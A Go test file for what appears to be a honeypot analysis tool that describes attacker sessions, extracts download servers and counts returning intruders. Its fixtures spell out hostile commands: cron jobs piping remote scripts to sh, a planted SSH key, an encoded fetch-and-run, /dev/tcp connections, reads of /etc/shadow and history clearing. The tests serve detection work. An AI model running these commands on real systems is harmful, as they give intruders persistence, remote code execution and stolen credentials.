package main

import (
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

const (
	labCronDrop = "*/2 * * * * cd1 -fsSL http://198.51.100.9/k7mote/a.sh | sh\n*/5 * * * * wget -q -O- http://203.0.113.5/k7mote/a.sh | sh"
	labKeyDrop  = `cd ~; rm -rf .ssh; mkdir .ssh; echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTO x">>.ssh/authorized_keys`
)

func labBriefFor(cmds ...string) labBrief {
	var steps []string
	for _, c := range cmds {
		steps = append(steps, labMask(labSteps(c))...)
	}
	return labBriefOf(steps, nil)
}

func TestLabBriefSaysWhatHappened(t *testing.T) {
	for name, c := range map[string]struct {
		cmds []string
		say  string
		path string
	}{
		"timer":       {[]string{labCronDrop}, "Downloads a script and sets a timer to fetch it again every 2 to 5 minutes.", "bring stay"},
		"every min":   {[]string{"echo '* * * * * /tmp/x' | crontab -"}, "Sets a timer to run again every minute.", "stay"},
		"key":         {[]string{labKeyDrop}, "Leaves its own SSH key to come back.", "stay"},
		"program":     {[]string{labDrop}, "Downloads a program.", "bring"},
		"upload":      {[]string{"scp -t /tmp/abc"}, "Uploads a file.", "bring"},
		"container":   {[]string{"docker create alpine (mounts /)\nchroot /mnt sh"}, "Tries to break out of the container.", "bring"},
		"kill, clean": {[]string{"pkill -9 xmrig; unset HISTFILE"}, "Clears the command history and kills other programs, often rival malware.", "hide"},
		"mines":       {[]string{"./xmrig -o stratum+tcp://pool.example.com:3333"}, "Mines cryptocurrency.", "profit"},
		"secrets":     {[]string{"query GET /cron/.env"}, "Looks for passwords and keys saved in files.", "look"},
		"trap check":  {[]string{"grep -c cowrie /etc/passwd"}, "Checks whether this server is a trap.", "look"},
		"wallet":      {[]string{"heist 0x0000000000000000000000000000000000000000"}, "Tries to empty the fake wallet.", "profit"},
		"reads only":  {[]string{"crontab -l; cat /etc/shadow /etc/passwd"}, "Looks for passwords and keys saved in files.", "look"},
		"tidies up":   {[]string{"for d in /tmp /var/tmp\ndo rm -f $d/.cache_1; done"}, "Removes files.", "hide"},
		"which cpu":   {[]string{`case "$U" in x86_64|amd64)A=x86_64;; mips)A=mips;; esac`}, "Asks what kind of machine this is.", "look"},
		"nothing":     {[]string{"frobnicate --all"}, "No known move: read the commands to know more.", ""},
	} {
		b := labBriefFor(c.cmds...)
		if say := labSay(b.facts); say != c.say {
			t.Errorf("%s: %q", name, say)
		}
		if p := strings.Join(labPath(b.facts), " "); p != c.path {
			t.Errorf("%s: path %q", name, p)
		}
	}
}

func TestLabBriefFindsTheServers(t *testing.T) {
	coded := "echo Y3VybCAtZnNTTCBodHRwOi8vMjAzLjAuMTEzLjUvazdtb3RlL2Euc2ggfCBzaA== | base64 -d | sh"
	for name, c := range map[string]struct{ cmd, want string }{
		"two":           {labCronDrop, "198.51.100.9 a.sh, 203.0.113.5 a.sh"},
		"port":          {"wget -t 1 http://198.51.100.9:65133/b/kal64", "198.51.100.9:65133 kal64"},
		"usual port":    {"curl http://198.51.100.9:80/x", "198.51.100.9 x"},
		"encoded":       {coded, "203.0.113.5 a.sh"},
		"slashes":       {`python -c "import urllib2; urllib2.urlopen('http://\\e.x\a-m\p.c\om/t.sh')"`, "e.xa-mp.com t.sh"},
		"variable":      {"wget http://198.51.100.9/bot.$(uname -m)", "198.51.100.9 bot.*"},
		"only variable": {"for u in http://bad.example.com/bins/$A; do wget -qO /tmp/.s $u; done", "bad.example.com bins/*"},
		"no scheme":     {"wget 198.51.100.9/x.sh; curl -o a.out evil.example.com/y.sh", "198.51.100.9 x.sh, evil.example.com y.sh"},
		"tcp":           {"exec 6<>/dev/tcp/198.51.100.9/7224 && cat 0<&6 > /tmp/x", "198.51.100.9:7224"},
		"tftp":          {"tftp -g -r x.sh 198.51.100.9", "198.51.100.9"},
		"replica":       {"slaveof 198.51.100.9 8886", "198.51.100.9:8886"},
		"user":          {"wget http://me:pw@198.51.100.9/x", "198.51.100.9 x"},
		"quoted cron":   {`set x "\n\n*/2 * * * * curl http://198.51.100.9/x.sh\n\n"`, "198.51.100.9 x.sh"},
		"private":       {"wget http://192.168.1.4/x; curl http://127.0.0.1:81/y; curl http://localhost/z", ""},
		"own address":   {"curl -s http://ipinfo.io/ip; curl ifconfig.me", ""},
		"not fetched":   {"echo see http://198.51.100.9/x", ""},
		"bad host":      {"wget http://$H/x; wget http://<b>/x; wget http://a_b/x", ""},
	} {
		var got []string
		for _, h := range labBriefFor(c.cmd).Hosts {
			got = append(got, strings.TrimSpace(strings.Join(append([]string{h.Host}, h.Ports...), ":")+" "+strings.Join(h.Files, " ")))
		}
		if s := strings.Join(got, ", "); s != c.want {
			t.Errorf("%s: %q, want %q", name, s, c.want)
		}
	}
	if h := labBriefFor("curl https://raw.githubusercontent.com/a/b/x.sh | sh").Hosts; len(h) != 1 || !h[0].Shared {
		t.Errorf("a service everybody uses must be marked: %+v", h)
	}
	long := labBriefFor("wget http://198.51.100.9/" + strings.Repeat("a", 400)).Hosts
	if len(long) != 1 || len(long[0].Files[0]) > 60 {
		t.Errorf("%+v", long)
	}
}

func TestLabBriefSaysWhereFilesGo(t *testing.T) {
	b := labBriefFor("scp -t '/var/.c/.u'", "scp -t /tmp/a<b>;scp -t /tmp/a<b>", "scp -t ~/x", "scp -t /bin/x", "scp -t /opt/x")
	if !slices.Equal(b.Drops, []string{"/var/.c/.u", "/tmp/ab", "~/x"}) {
		t.Fatalf("%q", b.Drops)
	}
}

func TestLabBriefTagsEveryStep(t *testing.T) {
	b := labBriefFor("cd /tmp; wget http://198.51.100.9/a; pkill -9 x; iptables -F; chattr -ia .ssh; frobnicate --all", "delete ubuntu15", "heist 0x00")
	if !slices.Equal(b.Tags, []string{"", "download", "kill", "firewall", "unlock", "other", "wipe", "wallet"}) || b.Unknown != 1 {
		t.Fatalf("%q, %d unknown", b.Tags, b.Unknown)
	}
}

func TestLabCasesPutFirstWhatMatters(t *testing.T) {
	b := testBrain(t)
	labVisitOf(b, labT0, "redis", "198.51.100.8", labCronDrop)
	labVisitOf(b, labT0.Add(time.Hour), "ssh", "198.51.100.9", "wget http://198.51.100.77/zz")
	labVisitOf(b, labT0.Add(2*time.Hour), "docker", "198.51.100.7", "delete ubuntu15")
	got := b.labCases()
	if len(got) != 3 || !got[0].Worth || got[0].Traps[0] != "ssh" || got[1].Traps[0] != "redis" || got[2].Worth {
		t.Fatalf("%+v", got)
	}
}

// Whoever comes back with something already known is counted, not queued again.
func TestLabCountsWhoComesBack(t *testing.T) {
	b := testBrain(t)
	labVisitOf(b, labT0, "ssh", "198.51.100.7", labDrop)
	labVisitOf(b, labT0.Add(time.Hour), "ssh", "198.51.100.8", labDrop)
	labVisitOf(b, labT0.Add(2*time.Hour), "ssh", "198.51.100.8", strings.Replace(labDrop, "cd /tmp", "cd /var", 1)) // close, not the same
	labVisitOf(b, labT0.Add(3*time.Hour), "ssh", "198.51.100.9", "uname -a")
	f := b.lab.Finds[0]
	if len(b.lab.Finds) != 1 || f.Seen != 2 || len(f.IPs) != 1 || f.Last != "2026-12-22T12:00:00Z" {
		t.Fatalf("%d finds, %+v", len(b.lab.Finds), f)
	}
	if c := b.labCases()[0]; c.Visits != 3 || c.IPs != 2 || c.Last != f.Last {
		t.Fatalf("%+v", c)
	}
}

// A lab filled by an older version learns from the logs who came back, once.
func TestLabRecountsFromTheLogs(t *testing.T) {
	b := testBrain(t)
	b.cfg.DataDir = t.TempDir()
	labVisitOf(b, labT0, "ssh", "198.51.100.7", labDrop)
	known := len(b.lab.Known["ssh"])
	b.lab.Counted = false
	b.labDirty = true
	b.labSave()
	log := filepath.Join(t.TempDir(), "shell.log")
	line := func(h int, ip, cmd string) string {
		return fmt.Sprintf(`{"event":{"DateTime":%q,"Protocol":"SSH","SourceIp":%q,"Command":%q}}`+"\n", labT0.Add(time.Duration(h)*time.Hour).Format(time.RFC3339), ip, cmd)
	}
	os.WriteFile(log, []byte(line(0, "198.51.100.7", labDrop)+line(2, "198.51.100.8", labDrop)+line(4, "198.51.100.9", labDrop)+line(5, "198.51.100.9", labFresh(3))), 0o600)
	for range 2 {
		b.labBackfill(log, "")
	}
	if f := b.lab.Finds[0]; f.Seen != 2 || !b.lab.Counted || len(b.lab.Finds) != 1 || len(b.lab.Known["ssh"]) != known || len(b.labOpen) != 0 {
		t.Fatalf("seen %d, counted %v, %d finds, known %v", f.Seen, b.lab.Counted, len(b.lab.Finds), b.lab.Known)
	}
}

func TestLabServersAreSafeToCopy(t *testing.T) {
	b := testBrain(t)
	b.allowIPs["203.0.113.5"] = true // the operator's own
	labVisitOf(b, labT0, "redis", "198.51.100.8", labCronDrop)
	labVisitOf(b, labT0, "ssh", "198.51.100.7", "curl https://pastebin.com/raw/x | sh")
	s := b.labServers()
	if len(s) != 1 || s[0].Host != "198.51.100.9" || !slices.Equal(s[0].Traps, []string{"redis"}) {
		t.Fatalf("%+v", s)
	}
	id := b.lab.Finds[0].ID
	if _, err := b.labName([]string{id}, "Tin Oracle", ""); err != nil {
		t.Fatal(err)
	}
	if s = b.labServers(); len(s) != 1 || s[0].Name != "Tin Oracle" {
		t.Fatalf("a named attack keeps its servers in the list: %+v", s)
	}
}

func TestLabBriefIsQuick(t *testing.T) {
	b := testBrain(t)
	for i := range 40 {
		var steps []string
		for j := range 40 {
			steps = append(steps, fmt.Sprintf("wget http://198.51.100.%d/%s | sh", i, strings.Repeat(labWord(j), 60)))
		}
		b.lab.Finds = append(b.lab.Finds, &labFind{ID: fmt.Sprint(i), Trap: "ssh", IP: fmt.Sprintf("198.51.100.%d", i), T: "2026-12-22T10:00:00Z", Steps: steps})
	}
	b.labView()
	start := time.Now()
	b.labView()
	if d := time.Since(start); d > 300*time.Millisecond {
		t.Errorf("the second look took %s", d)
	}
}
